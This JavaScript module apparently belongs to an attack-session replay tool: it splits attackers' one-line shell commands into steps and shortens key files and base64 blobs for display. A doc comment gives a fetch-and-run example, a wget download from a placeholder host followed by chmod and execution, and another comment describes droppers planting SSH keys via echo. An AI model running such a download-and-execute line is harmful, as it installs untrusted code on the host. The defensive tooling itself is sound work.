/**
 * Taking an attacker's command line apart for display.
 *
 * Shared by the replay, the session timeline and the plain-English
 * explanations, so all three agree on what one step is.
 */

import { closingParen } from "./shell/lex";

/**
 * "cd /tmp; wget http://x/a; chmod +x a; ./a" -> its four steps.
 *
 * Attacks here usually arrive as one line of a dozen steps. Clamped as a
 * whole, the replay showed the first step and "+700 characters", which hid
 * the fetch and the run, the part worth watching. Splits on ; and newlines
 * outside quotes, so a key or a string with a semicolon in it stays whole.
 */
export function splitSteps(command) {
  const steps = [];
  let current = "";
  let quote = null;
  for (let i = 0; i < command.length; i++) {
    const ch = command[i];
    if (quote) {
      if (ch === "\\" && quote === '"') {
        current += ch + (command[i + 1] ?? "");
        i++;
        continue;
      }
      if (ch === quote) quote = null;
      current += ch;
    } else if (ch === "'" || ch === '"') {
      quote = ch;
      current += ch;
    } else if (ch === "#" && (i === 0 || /[\s;]/.test(command[i - 1]))) {
      // A comment runs to the end of its line. Read as code, the apostrophe
      // in "# don't" opens a quote and swallows the rest of the script.
      const end = command.indexOf("\n", i);
      const stop = end === -1 ? command.length : end;
      current += command.slice(i, stop);
      i = stop - 1;
    } else if (ch === "$" && command[i + 1] === "(" && command[closingParen(command, i + 1) - 1] === ")") {
      // $(a; b) is one value being worked out, not two steps of the attack.
      const stop = closingParen(command, i + 1);
      current += command.slice(i, stop);
      i = stop - 1;
    } else if (ch === ";" || ch === "\n") {
      if (current.trim()) steps.push(current.trim());
      current = "";
    } else {
      current += ch;
    }
  }
  if (current.trim()) steps.push(current.trim());
  return steps.length ? steps : [command];
}

// Droppers push keys and binaries through `echo` as one base64 run. Shown
// whole, one key filled the transcript, so a long run keeps its first
// characters (enough to read "ssh-rsa AAAAB3Nza") and the rest of the step
// stays on screen. A step still longer than MAX_COMMAND_CHARS shows its
// opening, which is where the intent is. The full text is on hover.
const MAX_COMMAND_CHARS = 160;
const BLOB = /[A-Za-z0-9+/=_-]{40,}/g;
const BLOB_KEEP = 16;
// A whole key file pasted into an echo: its header says all there is to say.
const PEM = /(-----BEGIN [A-Z0-9 ]+-----)[\s\S]*?-----END [A-Z0-9 ]+-----/g;

/** Shortens a step for display: key files, then blobs, then the length. */
export function compactStep(full) {
  let omitted = 0;
  let text = full.replace(PEM, (block, header) => {
    omitted += block.length - header.length;
    return `${header}…`;
  });
  text = text.replace(BLOB, (run) => {
    omitted += run.length - BLOB_KEEP;
    return `${run.slice(0, BLOB_KEEP)}…`;
  });
  if (text.length > MAX_COMMAND_CHARS) {
    omitted += text.length - MAX_COMMAND_CHARS;
    text = `${text.slice(0, MAX_COMMAND_CHARS)}…`;
  }
  return { text, omitted };
}
